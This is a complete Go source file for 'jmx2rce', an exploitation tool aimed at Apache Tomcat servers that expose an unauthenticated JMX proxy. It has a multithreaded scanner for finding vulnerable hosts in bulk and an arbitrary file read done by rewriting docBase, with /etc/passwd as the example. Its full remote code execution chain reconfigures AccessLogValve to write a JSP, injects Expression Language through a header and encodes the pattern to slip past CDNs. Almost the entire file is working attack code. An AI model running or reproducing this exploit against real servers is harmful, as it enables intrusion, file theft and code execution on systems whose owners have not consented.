// jmx2rce - Tomcat JMX Proxy to RCE via AccessLogValve Injection
//
// Exploitation tool for Apache Tomcat instances exposing unauthenticated
// JMX proxy endpoints. Chains AccessLogValve reconfiguration with
// Expression Language injection for remote code execution.
//
// Author: hacktus
// License: For authorized security testing only
//
// Build: go build -o jmx2rce jmx2rce.go

package main

import (
	"bufio"
	"crypto/tls"
	"encoding/json"
	"flag"
	"fmt"
	"io"
	"net/http"
	"net/url"
	"os"
	"path"
	"strings"
	"sync"
	"time"
)

// ---------------------------------------------------------------------------
// Banner
// ---------------------------------------------------------------------------

const banner = `
     _____ __  ____  ___  ____  ________
    / /  |/  |/ /\ \/ / |/ _ \/ ___/ __/
 __/ / /|_/ /> <  )  /| / , _/ /__/ _/
/___/_/  /_/_/|_/_/|_|_/_/|_|\___/___/

Tomcat JMX Proxy → RCE via AccessLogValve Injection
By: hacktus
`

// ---------------------------------------------------------------------------
// ANSI Colors
// ---------------------------------------------------------------------------

var (
	colorGreen  = "\033[92m"
	colorRed    = "\033[91m"
	colorYellow = "\033[93m"
	colorCyan   = "\033[96m"
	colorBold   = "\033[1m"
	colorDim    = "\033[2m"
	colorReset  = "\033[0m"
)

func disableColor() {
	colorGreen = ""
	colorRed = ""
	colorYellow = ""
	colorCyan = ""
	colorBold = ""
	colorDim = ""
	colorReset = ""
}

func info(msg string)    { fmt.Printf("%s[*]%s %s\n", colorCyan, colorReset, msg) }
func success(msg string) { fmt.Printf("%s[+]%s %s\n", colorGreen, colorReset, msg) }
func warn(msg string)    { fmt.Printf("%s[!]%s %s\n", colorYellow, colorReset, msg) }
func errMsg(msg string)  { fmt.Printf("%s[-]%s %s\n", colorRed, colorReset, msg) }

func verboseLog(msg string, verbose bool) {
	if verbose {
		fmt.Printf("%s    >>> %s%s\n", colorDim, msg, colorReset)
	}
}

// ---------------------------------------------------------------------------
// Repeatable -header flag
// ---------------------------------------------------------------------------

type headerList []string

func (h *headerList) String() string { return strings.Join(*h, ", ") }
func (h *headerList) Set(val string) error {
	*h = append(*h, val)
	return nil
}

// ---------------------------------------------------------------------------
// JMX Proxy Client
// ---------------------------------------------------------------------------

const jmxPath = "/manager/jmxproxy/"

// Well-known ObjectNames
const (
	objServer         = "Catalina:type=Server"
	objConnectorHTTPS = "Catalina:type=Connector,port=443"
	objConnector8443  = "Catalina:type=Connector,port=8443"
	objAccessLogValve = "Catalina:type=Valve,host=localhost,name=AccessLogValve"
	objRootContext    = "Catalina:j2eeType=WebModule,name=//localhost/,J2EEApplication=none,J2EEServer=none"
)

// JMXProxy is the client for Tomcat's /manager/jmxproxy/ endpoint.
type JMXProxy struct {
	Host         string
	Scheme       string
	Timeout      time.Duration
	Verbose      bool
	BaseURL      string
	Headers      map[string]string
	HTTPClient   *http.Client
}

func newJMXProxy(host, scheme string, timeout int, verifySSL, verbose bool, extraHeaders map[string]string) *JMXProxy {
	host = strings.TrimRight(host, "/")
	transport := &http.Transport{
		TLSClientConfig: &tls.Config{InsecureSkipVerify: !verifySSL},
	}
	client := &http.Client{
		Timeout:   time.Duration(timeout) * time.Second,
		Transport: transport,
		// Don't follow redirects automatically
		CheckRedirect: func(req *http.Request, via []*http.Request) error {
			return http.ErrUseLastResponse
		},
	}
	headers := map[string]string{
		"User-Agent": "jmx2rce/1.0 hacktus",
	}
	for k, v := range extraHeaders {
		headers[k] = v
	}
	return &JMXProxy{
		Host:       host,
		Scheme:     scheme,
		Timeout:    time.Duration(timeout) * time.Second,
		Verbose:    verbose,
		BaseURL:    fmt.Sprintf("%s://%s%s", scheme, host, jmxPath),
		Headers:    headers,
		HTTPClient: client,
	}
}

func (j *JMXProxy) request(params string, extraHeaders map[string]string) (int, string, error) {
	rawURL := j.BaseURL + "?" + params
	verboseLog(fmt.Sprintf("GET %s", rawURL), j.Verbose)

	req, err := http.NewRequest("GET", rawURL, nil)
	if err != nil {
		return 0, "", err
	}
	for k, v := range j.Headers {
		req.Header.Set(k, v)
	}
	for k, v := range extraHeaders {
		req.Header.Set(k, v)
	}

	resp, err := j.HTTPClient.Do(req)
	if err != nil {
		verboseLog(fmt.Sprintf("Error: %v", err), j.Verbose)
		return 0, "", err
	}
	defer resp.Body.Close()

	bodyBytes, err := io.ReadAll(resp.Body)
	if err != nil {
		return resp.StatusCode, "", err
	}
	body := string(bodyBytes)
	truncated := body
	if len(truncated) > 200 {
		truncated = truncated[:200]
	}
	verboseLog(fmt.Sprintf("Response %d: %s", resp.StatusCode, truncated), j.Verbose)
	return resp.StatusCode, body, nil
}

func (j *JMXProxy) rawGet(rawURL string, extraHeaders map[string]string) (int, string, error) {
	verboseLog(fmt.Sprintf("GET %s", rawURL), j.Verbose)

	req, err := http.NewRequest("GET", rawURL, nil)
	if err != nil {
		return 0, "", err
	}
	for k, v := range j.Headers {
		req.Header.Set(k, v)
	}
	for k, v := range extraHeaders {
		req.Header.Set(k, v)
	}

	resp, err := j.HTTPClient.Do(req)
	if err != nil {
		verboseLog(fmt.Sprintf("Error: %v", err), j.Verbose)
		return 0, "", err
	}
	defer resp.Body.Close()

	bodyBytes, err := io.ReadAll(resp.Body)
	if err != nil {
		return resp.StatusCode, "", err
	}
	body := string(bodyBytes)
	truncated := body
	if len(truncated) > 300 {
		truncated = truncated[:300]
	}
	verboseLog(fmt.Sprintf("Response %d: %s", resp.StatusCode, truncated), j.Verbose)
	return resp.StatusCode, body, nil
}

// -- JMX Operations -------------------------------------------------------

func (j *JMXProxy) getAttribute(objectName, attribute string) (int, string, error) {
	params := url.Values{}
	params.Set("get", objectName)
	params.Set("att", attribute)
	return j.request(params.Encode(), nil)
}

func (j *JMXProxy) setAttribute(objectName, attribute, value string) (int, string, error) {
	params := url.Values{}
	params.Set("set", objectName)
	params.Set("att", attribute)
	params.Set("val", value)
	return j.request(params.Encode(), nil)
}

func (j *JMXProxy) invoke(objectName, operation, ps string) (int, string, error) {
	params := url.Values{}
	params.Set("invoke", objectName)
	params.Set("op", operation)
	if ps != "" {
		params.Set("ps", ps)
	}
	return j.request(params.Encode(), nil)
}

func (j *JMXProxy) query(pattern string) (int, string, error) {
	params := url.Values{}
	params.Set("qry", pattern)
	return j.request(params.Encode(), nil)
}

// -- Convenience Methods --------------------------------------------------

func (j *JMXProxy) getServerInfo() (bool, string) {
	status, body, err := j.getAttribute(objServer, "serverInfo")
	if err != nil {
		return false, err.Error()
	}
	if status == 200 && strings.Contains(body, "OK") {
		for _, line := range strings.Split(body, "\n") {
			if strings.Contains(line, "Apache Tomcat") {
				idx := strings.Index(line, "Apache Tomcat")
				if idx >= 0 {
					return true, strings.TrimSpace(line[idx:])
				}
				parts := strings.Split(strings.TrimSpace(line), " - ")
				return true, strings.TrimSpace(parts[len(parts)-1])
			}
		}
		return true, strings.TrimSpace(body)
	}
	return false, fmt.Sprintf("HTTP %d", status)
}

func (j *JMXProxy) findConnector() string {
	candidates := []string{
		objConnectorHTTPS,
		objConnector8443,
		"Catalina:type=Connector,port=8080",
		"Catalina:type=Connector,port=80",
	}
	for _, c := range candidates {
		status, body, err := j.getAttribute(c, "scheme")
		if err == nil && status == 200 && strings.Contains(body, "OK") {
			verboseLog(fmt.Sprintf("Found connector: %s", c), j.Verbose)
			return c
		}
	}
	// Query for any connector
	status, body, err := j.query("Catalina:type=Connector,*")
	if err == nil && status == 200 && strings.Contains(body, "OK") {
		for _, line := range strings.Split(body, "\n") {
			line = strings.TrimSpace(line)
			if strings.HasPrefix(line, "Name: ") && strings.Contains(line, "Connector") {
				name := strings.TrimPrefix(line, "Name: ")
				name = strings.TrimSpace(name)
				verboseLog(fmt.Sprintf("Found connector via query: %s", name), j.Verbose)
				return name
			}
		}
	}
	return ""
}

func (j *JMXProxy) findAccessLogValve() string {
	candidates := []string{
		objAccessLogValve,
		"Catalina:type=Valve,host=localhost,name=AccessLogValve,seq=1",
	}
	for _, v := range candidates {
		status, body, err := j.getAttribute(v, "directory")
		if err == nil && status == 200 && strings.Contains(body, "OK") {
			verboseLog(fmt.Sprintf("Found valve: %s", v), j.Verbose)
			return v
		}
	}
	// Query for it
	status, body, err := j.query("Catalina:type=Valve,*")
	if err == nil && status == 200 {
		for _, line := range strings.Split(body, "\n") {
			line = strings.TrimSpace(line)
			if strings.Contains(line, "AccessLogValve") && strings.HasPrefix(line, "Name: ") {
				name := strings.TrimPrefix(line, "Name: ")
				name = strings.TrimSpace(name)
				verboseLog(fmt.Sprintf("Found valve via query: %s", name), j.Verbose)
				return name
			}
		}
	}
	return ""
}

// ---------------------------------------------------------------------------
// Scan Command
// ---------------------------------------------------------------------------

type scanResult struct {
	Host    string `json:"host"`
	Version string `json:"version"`
}

func cmdScan(hosts []string, threads, timeout int, scheme string, verifySSL, verbose, quiet bool, output string, extraHeaders map[string]string) {
	if len(hosts) == 0 {
		errMsg("No hosts to scan")
		os.Exit(1)
	}

	info(fmt.Sprintf("Scanning %d host(s) with %d threads, timeout %ds", len(hosts), threads, timeout))

	var (
		mu         sync.Mutex
		vulnerable []scanResult
		wg         sync.WaitGroup
		sem        = make(chan struct{}, threads)
	)

	for _, h := range hosts {
		wg.Add(1)
		sem <- struct{}{}
		go func(host string) {
			defer wg.Done()
			defer func() { <-sem }()

			proxy := newJMXProxy(host, scheme, timeout, verifySSL, verbose, extraHeaders)
			isVuln, version := proxy.getServerInfo()

			mu.Lock()
			defer mu.Unlock()
			if isVuln {
				success(fmt.Sprintf("%s - %sVULNERABLE%s - %s", host, colorGreen, colorReset, version))
				vulnerable = append(vulnerable, scanResult{Host: host, Version: version})
			} else {
				if !quiet {
					errMsg(fmt.Sprintf("%s - not vulnerable (%s)", host, version))
				}
			}
		}(h)
	}
	wg.Wait()

	fmt.Println()
	if len(vulnerable) > 0 {
		success(fmt.Sprintf("Found %d vulnerable host(s):", len(vulnerable)))
		for _, v := range vulnerable {
			fmt.Printf("  %s%s%s - %s\n", colorGreen, v.Host, colorReset, v.Version)
		}
	} else {
		warn("No vulnerable hosts found")
	}

	if output != "" {
		data, err := json.MarshalIndent(vulnerable, "", "  ")
		if err != nil {
			errMsg(fmt.Sprintf("Failed to marshal JSON: %v", err))
			return
		}
		if err := os.WriteFile(output, data, 0644); err != nil {
			errMsg(fmt.Sprintf("Failed to write output: %v", err))
			return
		}
		info(fmt.Sprintf("Results saved to %s", output))
	}
}

// ---------------------------------------------------------------------------
// Read Command
// ---------------------------------------------------------------------------

func cmdRead(host, scheme, filePath string, timeout int, verifySSL, verbose bool, extraHeaders map[string]string) {
	proxy := newJMXProxy(host, scheme, timeout, verifySSL, verbose, extraHeaders)

	directory := path.Dir(filePath)
	filename := path.Base(filePath)

	if directory == "" || filename == "" || directory == "." {
		errMsg(fmt.Sprintf("Invalid path: %s (need both directory and filename)", filePath))
		os.Exit(1)
	}

	info(fmt.Sprintf("Target: %s", host))
	info(fmt.Sprintf("Reading: %s", filePath))
	info(fmt.Sprintf("  Directory: %s", directory))
	info(fmt.Sprintf("  Filename:  %s", filename))

	// Step 1: Save original docBase
	info("Saving original docBase...")
	status, body, err := proxy.getAttribute(objRootContext, "docBase")
	if err != nil || status != 200 || !strings.Contains(body, "OK") {
		errMsg(fmt.Sprintf("Failed to read current docBase: HTTP %d", status))
		if verbose && body != "" {
			errMsg(fmt.Sprintf("Response: %s", body))
		}
		os.Exit(1)
	}

	parts := strings.Split(strings.TrimSpace(body), " - ")
	originalDocBase := strings.TrimSpace(parts[len(parts)-1])
	success(fmt.Sprintf("Original docBase: %s", originalDocBase))

	// Step 2: Set docBase to target directory
	info(fmt.Sprintf("Setting docBase to %s...", directory))
	status, body, err = proxy.setAttribute(objRootContext, "docBase", directory)
	if err != nil || status != 200 || !strings.Contains(body, "OK") {
		errMsg(fmt.Sprintf("Failed to set docBase: HTTP %d", status))
		os.Exit(1)
	}
	success("docBase updated")

	// Step 3: Reload context
	info("Reloading ROOT context...")
	status, _, err = proxy.invoke(objRootContext, "reload", "")
	if err != nil || status != 200 {
		warn(fmt.Sprintf("Reload returned HTTP %d (may still work)", status))
	}

	time.Sleep(500 * time.Millisecond)

	// Step 4: Fetch the file
	info(fmt.Sprintf("Fetching /%s...", filename))
	fileURL := fmt.Sprintf("%s://%s/%s", scheme, host, filename)
	status, content, err := proxy.rawGet(fileURL, nil)
	if err != nil {
		errMsg(fmt.Sprintf("Failed to fetch file: %v", err))
	} else if status == 200 {
		success(fmt.Sprintf("File content (%d bytes):", len(content)))
		fmt.Printf("\n%s%s%s\n", colorCyan, strings.Repeat("=", 60), colorReset)
		fmt.Print(content)
		fmt.Printf("%s%s%s\n\n", colorCyan, strings.Repeat("=", 60), colorReset)
	} else {
		errMsg(fmt.Sprintf("Failed to fetch file: HTTP %d", status))
	}

	// Step 5: Restore original docBase
	info(fmt.Sprintf("Restoring docBase to %s...", originalDocBase))
	status, body, err = proxy.setAttribute(objRootContext, "docBase", originalDocBase)
	if err == nil && status == 200 && strings.Contains(body, "OK") {
		success("docBase restored")
	} else {
		warn(fmt.Sprintf("Failed to restore docBase: HTTP %d", status))
	}

	// Reload again
	proxy.invoke(objRootContext, "reload", "")
	success("Context reloaded")
}

// ---------------------------------------------------------------------------
// RCE Command
// ---------------------------------------------------------------------------

func cmdRCE(host, scheme, payload string, timeout int, verifySSL, verbose bool, extraHeaders map[string]string) {
	proxy := newJMXProxy(host, scheme, timeout, verifySSL, verbose, extraHeaders)

	defaultPayload := "PROOF_${7*7*7}_ADDR_${pageContext.request.localAddr}_NAME_${pageContext.request.serverName}"
	if payload == "" {
		payload = defaultPayload
	}

	timestamp := time.Now().Unix()
	jspPrefix := fmt.Sprintf("pwned_%d", timestamp)
	jspFilename := fmt.Sprintf("%s.jsp", jspPrefix)
	logDir := "webapps/ROOT"

	info(fmt.Sprintf("Target: %s", host))
	info(fmt.Sprintf("Payload: %s", payload))
	info(fmt.Sprintf("JSP file: %s", jspFilename))
	fmt.Println()

	// -- Step 1: Find and configure connector --------------------------------
	info("Step 1: Finding HTTPS connector and setting relaxedQueryChars...")
	connector := proxy.findConnector()
	if connector == "" {
		warn("Could not find connector via query, using default (port=443)")
		connector = objConnectorHTTPS
	}

	status, body, _ := proxy.setAttribute(connector, "relaxedQueryChars", "{}[]|")
	if status == 200 && strings.Contains(body, "OK") {
		success(fmt.Sprintf("relaxedQueryChars set on %s", connector))
	} else {
		warn(fmt.Sprintf("Could not set relaxedQueryChars (HTTP %d) - continuing anyway", status))
		verboseLog(fmt.Sprintf("Response: %s", body), proxy.Verbose)
	}

	// -- Step 2: Configure AccessLogValve ------------------------------------
	info("Step 2: Configuring AccessLogValve for JSP injection...")
	valve := proxy.findAccessLogValve()
	if valve == "" {
		warn("Could not find AccessLogValve via query, using default")
		valve = objAccessLogValve
	}

	// Triple URL encoding for CDN traversal:
	//   %2525 -> CDN: %25 -> Tomcat: %
	//   %257B -> CDN: %7B -> Tomcat: {
	//   %257D -> CDN: %7D -> Tomcat: }
	//   Final at Tomcat: %{X-Payload}i
	accessLogPattern := "%2525%257BX-Payload%257Di"

	valveSettings := []struct{ attr, val string }{
		{"directory", logDir},
		{"prefix", jspPrefix},
		{"suffix", ".jsp"},
		{"pattern", accessLogPattern},
		{"rotatable", "false"},
		{"buffered", "false"},
	}

	for _, s := range valveSettings {
		status, body, _ = proxy.setAttribute(valve, s.attr, s.val)
		if status == 200 && strings.Contains(body, "OK") {
			success(fmt.Sprintf("  %s = %s", s.attr, s.val))
		} else {
			errMsg(fmt.Sprintf("  Failed to set %s: HTTP %d", s.attr, status))
			verboseLog(fmt.Sprintf("Response: %s", body), proxy.Verbose)
			if s.attr == "directory" || s.attr == "prefix" || s.attr == "pattern" {
				errMsg("Critical attribute failed. Aborting.")
				os.Exit(1)
			}
		}
	}

	// -- Step 3: Rotate the log to create the JSP file -----------------------
	info("Step 3: Invoking rotate() to open new log file...")
	status, body, _ = proxy.invoke(valve, "rotate", jspFilename)
	if status == 200 {
		success(fmt.Sprintf("rotate() invoked - %s should be created", jspFilename))
	} else {
		warn(fmt.Sprintf("rotate() returned HTTP %d - trying alternative approach", status))
		verboseLog(fmt.Sprintf("Response: %s", body), proxy.Verbose)
	}

	time.Sleep(500 * time.Millisecond)

	// -- Step 4: Set ROOT docBase to see the log file ------------------------
	info("Step 4: Setting ROOT docBase to serve the JSP...")

	// Save original docBase
	originalDocBase := "ROOT"
	status, body, err := proxy.getAttribute(objRootContext, "docBase")
	if err == nil && status == 200 && strings.Contains(body, "OK") {
		parts := strings.Split(strings.TrimSpace(body), " - ")
		originalDocBase = strings.TrimSpace(parts[len(parts)-1])
		verboseLog(fmt.Sprintf("Original docBase: %s", originalDocBase), proxy.Verbose)
	}

	status, body, _ = proxy.setAttribute(objRootContext, "docBase", logDir)
	if status == 200 && strings.Contains(body, "OK") {
		success(fmt.Sprintf("docBase set to %s", logDir))
	} else {
		errMsg(fmt.Sprintf("Failed to set docBase: HTTP %d", status))
	}

	// -- Step 5: Reload context ----------------------------------------------
	info("Step 5: Reloading ROOT context...")
	status, _, _ = proxy.invoke(objRootContext, "reload", "")
	if status == 200 {
		success("ROOT context reloaded")
	} else {
		warn(fmt.Sprintf("Reload returned HTTP %d", status))
	}

	time.Sleep(1 * time.Second)

	// -- Step 6: Send request with EL payload in header ----------------------
	info("Step 6: Sending request with EL payload in X-Payload header...")
	triggerURL := fmt.Sprintf("%s://%s/anything_%d", scheme, host, timestamp)
	status, _, err = proxy.rawGet(triggerURL, map[string]string{"X-Payload": payload})
	if err != nil {
		warn(fmt.Sprintf("Trigger request: %v (may still work)", err))
	} else {
		success(fmt.Sprintf("Trigger request sent (HTTP %d)", status))
	}

	time.Sleep(500 * time.Millisecond)

	// -- Step 7: Access the JSP to execute the payload -----------------------
	info(fmt.Sprintf("Step 7: Accessing %s to trigger EL evaluation...", jspFilename))
	jspURL := fmt.Sprintf("%s://%s/%s", scheme, host, jspFilename)
	status, body, err = proxy.rawGet(jspURL, nil)
	if err != nil {
		errMsg(fmt.Sprintf("Failed to access JSP: %v", err))
	} else if status == 200 {
		success(fmt.Sprintf("JSP executed! Response (%d bytes):", len(body)))
		fmt.Printf("\n%s%s%s\n", colorGreen, strings.Repeat("=", 60), colorReset)
		fmt.Print(body)
		fmt.Printf("%s%s%s\n\n", colorGreen, strings.Repeat("=", 60), colorReset)

		if strings.Contains(body, "PROOF_343_") {
			success("EL evaluation confirmed! (7*7*7 = 343)")
		} else if strings.Contains(body, "${") {
			warn("EL expressions were NOT evaluated (returned raw). Tomcat may have EL disabled.")
		} else {
			info("Response received - check output above for payload results")
		}
	} else {
		errMsg(fmt.Sprintf("JSP access returned HTTP %d", status))
		if body != "" && len(body) <= 500 {
			fmt.Println(body)
		} else if body != "" {
			fmt.Println(body[:500])
		}
	}

	fmt.Println()
	warn(fmt.Sprintf("Remember to run cleanup: jmx2rce cleanup -H %s", host))
}

// ---------------------------------------------------------------------------
// Cleanup Command
// ---------------------------------------------------------------------------

func cmdCleanup(host, scheme, docbase string, timeout int, verifySSL, verbose bool, extraHeaders map[string]string) {
	proxy := newJMXProxy(host, scheme, timeout, verifySSL, verbose, extraHeaders)

	info(fmt.Sprintf("Cleaning up %s...", host))
	fmt.Println()

	// Restore AccessLogValve defaults
	info("Restoring AccessLogValve to defaults...")
	valve := proxy.findAccessLogValve()
	if valve == "" {
		valve = objAccessLogValve
	}

	defaults := []struct{ attr, val string }{
		{"directory", "logs"},
		{"prefix", "localhost_access_log"},
		{"suffix", ".txt"},
		{"pattern", "common"},
		{"rotatable", "true"},
		{"buffered", "true"},
	}

	for _, d := range defaults {
		status, body, _ := proxy.setAttribute(valve, d.attr, d.val)
		if status == 200 && strings.Contains(body, "OK") {
			success(fmt.Sprintf("  %s = %s", d.attr, d.val))
		} else {
			warn(fmt.Sprintf("  Failed to restore %s: HTTP %d", d.attr, status))
		}
	}

	// Restore ROOT docBase
	info("Restoring ROOT docBase...")
	status, body, _ := proxy.setAttribute(objRootContext, "docBase", docbase)
	if status == 200 && strings.Contains(body, "OK") {
		success(fmt.Sprintf("  docBase = %s", docbase))
	} else {
		warn(fmt.Sprintf("  Failed to restore docBase: HTTP %d", status))
	}

	// Reload context
	info("Reloading ROOT context...")
	status, _, _ = proxy.invoke(objRootContext, "reload", "")
	if status == 200 {
		success("  Context reloaded")
	} else {
		warn(fmt.Sprintf("  Reload returned HTTP %d", status))
	}

	// Remove relaxedQueryChars
	info("Removing relaxedQueryChars from connector...")
	connector := proxy.findConnector()
	if connector == "" {
		connector = objConnectorHTTPS
	}
	status, body, _ = proxy.setAttribute(connector, "relaxedQueryChars", "")
	if status == 200 && strings.Contains(body, "OK") {
		success("  relaxedQueryChars cleared")
	} else {
		warn(fmt.Sprintf("  Failed to clear relaxedQueryChars: HTTP %d", status))
	}

	fmt.Println()
	success("Cleanup complete")
}

// ---------------------------------------------------------------------------
// Parse extra headers from -header flags
// ---------------------------------------------------------------------------

func parseHeaders(raw []string) map[string]string {
	headers := make(map[string]string)
	for _, h := range raw {
		idx := strings.Index(h, ":")
		if idx < 0 {
			errMsg(fmt.Sprintf("Invalid header format: %s  (expected NAME:VALUE)", h))
			os.Exit(1)
		}
		key := strings.TrimSpace(h[:idx])
		val := strings.TrimSpace(h[idx+1:])
		headers[key] = val
	}
	return headers
}

// ---------------------------------------------------------------------------
// Load hosts from file
// ---------------------------------------------------------------------------

func loadHosts(filePath string) ([]string, error) {
	f, err := os.Open(filePath)
	if err != nil {
		return nil, err
	}
	defer f.Close()

	var hosts []string
	scanner := bufio.NewScanner(f)
	for scanner.Scan() {
		line := strings.TrimSpace(scanner.Text())
		if line != "" && !strings.HasPrefix(line, "#") {
			hosts = append(hosts, line)
		}
	}
	return hosts, scanner.Err()
}

// ---------------------------------------------------------------------------
// Usage / Help
// ---------------------------------------------------------------------------

func printUsage() {
	fmt.Fprintf(os.Stderr, `Usage: jmx2rce <command> [options]

Commands:
  scan      Scan hosts for unauthenticated JMX proxy
  read      Arbitrary file read via docBase reconfiguration
  rce       Full RCE chain via AccessLogValve injection
  cleanup   Restore original server state

Global Options:
  -q              Suppress banner and non-essential output
  -v              Full request/response logging
  -verify         Enable SSL certificate verification (disabled by default)
  -scheme string  URL scheme: http or https (default "https")
  -header NAME:VALUE  Add custom header (repeatable)
  -no-color       Disable colored output

Examples:
  # Scan for vulnerable hosts
  jmx2rce scan -f targets.txt -t 50

  # Scan a single host
  jmx2rce scan -H target.com

  # Read /etc/passwd from a vulnerable host
  jmx2rce read -H target.com -p /etc/passwd

  # Full RCE chain
  jmx2rce rce -H target.com

  # Custom EL payload
  jmx2rce rce -H target.com -payload '${System.getProperty("user.name")}'

  # Cleanup after testing
  jmx2rce cleanup -H target.com
`)
}

// ---------------------------------------------------------------------------
// Main
// ---------------------------------------------------------------------------

func main() {
	// We need to handle subcommands manually since Go's flag package
	// doesn't have built-in subcommand support like argparse.

	if len(os.Args) < 2 {
		printUsage()
		os.Exit(1)
	}

	// Parse global flags that appear before the subcommand.
	// We'll also accept them after the subcommand for convenience.

	// Find the subcommand position
	var subCmd string
	var subCmdIdx int
	validCmds := map[string]bool{"scan": true, "read": true, "rce": true, "cleanup": true}

	for i := 1; i < len(os.Args); i++ {
		arg := os.Args[i]
		if validCmds[arg] {
			subCmd = arg
			subCmdIdx = i
			break
		}
		if arg == "-h" || arg == "--help" || arg == "-help" {
			printUsage()
			os.Exit(0)
		}
	}

	if subCmd == "" {
		// Check if it's just a help flag
		for _, arg := range os.Args[1:] {
			if arg == "-h" || arg == "--help" || arg == "-help" {
				printUsage()
				os.Exit(0)
			}
		}
		errMsg(fmt.Sprintf("Unknown command: %s", os.Args[1]))
		printUsage()
		os.Exit(1)
	}

	// Merge all args: global flags before subcommand + flags after subcommand
	mergedArgs := append(os.Args[1:subCmdIdx], os.Args[subCmdIdx+1:]...)

	// Create a unified flagset with global + subcommand-specific flags
	fs := flag.NewFlagSet("jmx2rce", flag.ExitOnError)

	// Global flags
	quiet := fs.Bool("q", false, "Suppress banner and non-essential output")
	verbose := fs.Bool("v", false, "Full request/response logging")
	verify := fs.Bool("verify", false, "Enable SSL certificate verification")
	scheme := fs.String("scheme", "https", "URL scheme: http or https")
	noColor := fs.Bool("no-color", false, "Disable colored output")
	var headers headerList
	fs.Var(&headers, "header", "Add custom header NAME:VALUE (repeatable)")

	// Subcommand-specific flags
	var (
		flagFile    string
		flagHost    string
		flagThreads int
		flagTimeout int
		flagOutput  string
		flagPath    string
		flagPayload string
		flagDocbase string
	)

	switch subCmd {
	case "scan":
		fs.StringVar(&flagFile, "f", "", "File with one hostname per line")
		fs.StringVar(&flagHost, "H", "", "Single hostname to scan")
		fs.IntVar(&flagThreads, "t", 20, "Number of parallel threads")
		fs.IntVar(&flagTimeout, "timeout", 5, "Request timeout in seconds")
		fs.StringVar(&flagOutput, "o", "", "Save results as JSON")
	case "read":
		fs.StringVar(&flagHost, "H", "", "Target hostname (required)")
		fs.StringVar(&flagPath, "p", "", "File path to read, e.g. /etc/passwd (required)")
		fs.IntVar(&flagTimeout, "timeout", 10, "Request timeout in seconds")
	case "rce":
		fs.StringVar(&flagHost, "H", "", "Target hostname (required)")
		fs.StringVar(&flagPayload, "payload", "", "Custom EL payload (default: proof-of-concept)")
		fs.IntVar(&flagTimeout, "timeout", 15, "Request timeout in seconds")
	case "cleanup":
		fs.StringVar(&flagHost, "H", "", "Target hostname (required)")
		fs.StringVar(&flagDocbase, "docbase", "ROOT", "Original docBase value")
		fs.IntVar(&flagTimeout, "timeout", 10, "Request timeout in seconds")
	}

	fs.Parse(mergedArgs)

	// Apply color/quiet settings
	if *noColor || *quiet {
		disableColor()
	}

	if !*quiet {
		fmt.Print(banner)
	}

	extraHeaders := parseHeaders(headers)

	// Dispatch
	switch subCmd {
	case "scan":
		var hosts []string
		if flagFile != "" {
			var err error
			hosts, err = loadHosts(flagFile)
			if err != nil {
				errMsg(fmt.Sprintf("Failed to read file: %v", err))
				os.Exit(1)
			}
		} else if flagHost != "" {
			hosts = []string{flagHost}
		} else {
			errMsg("Provide -H <host> or -f <file>")
			os.Exit(1)
		}
		cmdScan(hosts, flagThreads, flagTimeout, *scheme, *verify, *verbose, *quiet, flagOutput, extraHeaders)

	case "read":
		if flagHost == "" {
			errMsg("-H <host> is required")
			os.Exit(1)
		}
		if flagPath == "" {
			errMsg("-p <path> is required")
			os.Exit(1)
		}
		cmdRead(flagHost, *scheme, flagPath, flagTimeout, *verify, *verbose, extraHeaders)

	case "rce":
		if flagHost == "" {
			errMsg("-H <host> is required")
			os.Exit(1)
		}
		cmdRCE(flagHost, *scheme, flagPayload, flagTimeout, *verify, *verbose, extraHeaders)

	case "cleanup":
		if flagHost == "" {
			errMsg("-H <host> is required")
			os.Exit(1)
		}
		cmdCleanup(flagHost, *scheme, flagDocbase, flagTimeout, *verify, *verbose, extraHeaders)
	}
}
